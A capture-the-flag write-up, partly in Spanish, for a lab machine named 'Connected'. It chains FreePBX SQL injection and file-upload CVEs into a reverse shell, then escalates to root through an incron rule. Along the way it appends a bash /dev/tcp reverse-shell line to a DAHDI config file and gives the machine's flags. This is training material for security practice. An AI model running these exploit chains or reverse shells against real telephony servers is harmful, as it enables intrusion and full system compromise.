# Connected
## Descripción

Connected is an easy-difficulty Linux machine built around a FreePBX-based VoIP administration portal. Fingerprinting the exposed FreePBX version reveals that the instance is vulnerable to CVE-2025-57819, an unauthenticated SQL Injection in the Endpoint Manager module that can be exploited to plant a rogue administrator account. The instance is also vulnerable to CVE-2025-61678, an authenticated arbitrary file upload flaw in the same module through which a PHP webshell is uploaded using the rogue account. Both flaws are chained together, and command execution is obtained as the asterisk service account, providing a foothold on the box. For privilege escalation, enumeration reveals a dangerous incron configuration that can be abused. A system-wide watch triggers a helper script that runs as root whenever a specific spool file is written to. That helper reinitialises the DAHDI telephony service using a configuration file that is editable by the asterisk user. A reverse shell payload is injected into that configuration file, and the watched event is triggered, resulting in a shell as root.

## Proof of Concept

1. Escaneo de puertos con nmap. Se detecta SSH en el puerto 22, y un servidor Apache con PHP 7.4 sobre CentOS en los puertos 80 y 443. El certificado TLS expone el commonName=pbxconnect, lo que sugiere un despliegue de FreePBX/Asterisk.

Payload usado:

nmap -sC -sV 10.129.241.38

![01](evidence/01.png)

2. Se agrega la entrada correspondiente a /etc/hosts para resolver el dominio al que redirige el puerto 80.

Payload usado:

echo "10.129.241.38 connected.htb" | sudo tee -a /etc/hosts

![02](evidence/02.png)

3. Al navegar a connected.htb se carga el panel de administración de FreePBX. En el footer de la página se identifica la versión exacta: FreePBX 16.0.40.7.

![03](evidence/03.png)

4. Se busca información sobre vulnerabilidades conocidas para esa versión y se encuentra un PoC público que encadena la CVE-2025-57819 (SQLi no autenticada para crear un admin) con la CVE-2025-61678 (subida de archivos arbitraria autenticada) para lograr RCE. Se clona el repositorio.

Payload usado:

git clone https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE.git
cd FreePBX-CVE-2025-57819-RCE

![04](evidence/04.png)

5. Se levanta un listener y se ejecuta el exploit indicando el host remoto, la IP de callback y el puerto.

Payload usado:

nc -nvlp 4444
python3 exploit.py --rhost connected.htb --lhost 10.10.15.24 --lport 4444

El script crea un usuario administrador falso mediante la inyección SQL apilada, se autentica en el panel de FreePBX con esas credenciales, sube un webshell a través de la falla de subida de archivos y finalmente lo invoca para enviar una reverse shell hacia el listener.

![05](evidence/05.png)
![06](evidence/06.png)

6. Se recibe la conexión reversa en el listener, obteniendo una shell como el usuario de servicio asterisk.

id

![07](evidence/07.png)

7. Se lee la flag de usuario desde el home de asterisk.

cat /home/asterisk/user.txt

![08](evidence/08.png)

8. No se encuentran binarios SUID ni entradas de sudo aprovechables, así que se amplía la enumeración hacia la automatización de tareas. Se revisa la configuración de incron a nivel de sistema en /etc/incron.d/, y se encuentra una regla que vigila un archivo spool de Asterisk: cualquier evento de escritura sobre /var/spool/asterisk/sysadmin/dahdi_restart dispara la ejecución de /usr/sbin/sysadmin_dahdi_restart como root, ya que las tablas bajo /etc/incron.d/ corren siempre con privilegios de root sin importar qué usuario dispare el evento.

cat /etc/incron.d/*

![09](evidence/09.png)

9. Se revisa el directorio de configuración de DAHDI para confirmar que el script de reinicio consume algún archivo controlable por asterisk. Se verifica que /etc/dahdi/init.conf es escribible por ese usuario.

ls -l /etc/dahdi/init.conf

![10](evidence/10.png)

10. Como el proceso de reinicio de DAHDI hace *source* de ese archivo como si fuera un script de shell, se le agrega al final una reverse shell.

Payload usado: echo 'bash -c "bash -i >& /dev/tcp/10.10.15.24/1234 0>&1" &' >> /etc/dahdi/init.conf

![11](evidence/11.png)

11. Se levanta un nuevo listener en el puerto indicado y se dispara el evento vigilado por incron escribiendo sobre el archivo spool correspondiente.

Payload usado:
nc -lvnp 1234
echo "restart" > /var/spool/asterisk/sysadmin/dahdi_restart

Esto hace que incrond ejecute el script de reinicio de DAHDI como root, el cual al hacer *source* de init.conf termina ejecutando también la reverse shell inyectada, recibiéndola en el listener ya con privilegios de root.

id
cat /root/root.txt

![12](evidence/12.png)

User flag: e8433d0afa3bd15795475166efd7ed82
Root flag: 2f85daa0702ef7e62d3128ea87ef37
